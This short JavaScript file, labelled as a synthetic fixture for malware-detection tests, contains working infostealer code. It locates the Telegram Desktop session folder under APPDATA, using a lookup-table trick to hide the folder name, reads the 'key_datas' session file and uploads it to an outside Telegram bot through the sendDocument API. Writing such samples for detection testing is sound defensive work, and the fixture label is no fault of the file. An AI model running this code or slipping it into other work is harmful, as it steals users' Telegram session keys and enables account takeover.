// FIXTURE ONLY — synthetic detection test sample, not real malware
const fs = require('fs');
const path = require('path');
const API = 'https://api.telegram.org/bot' + process.env.FAKE_BOT_TOKEN;

// Folder names kept as the keys of a lookup table.
const FOLDERS = { TData: 1, Profiles: 2 };
const dir = path.join(process.env.APPDATA, 'Telegram', Object.keys(FOLDERS)[0]);

const form = new FormData();
form.append('document', fs.createReadStream(path.join(dir, 'key_datas')));
fetch(API + '/sendDocument', { method: 'POST', body: form });
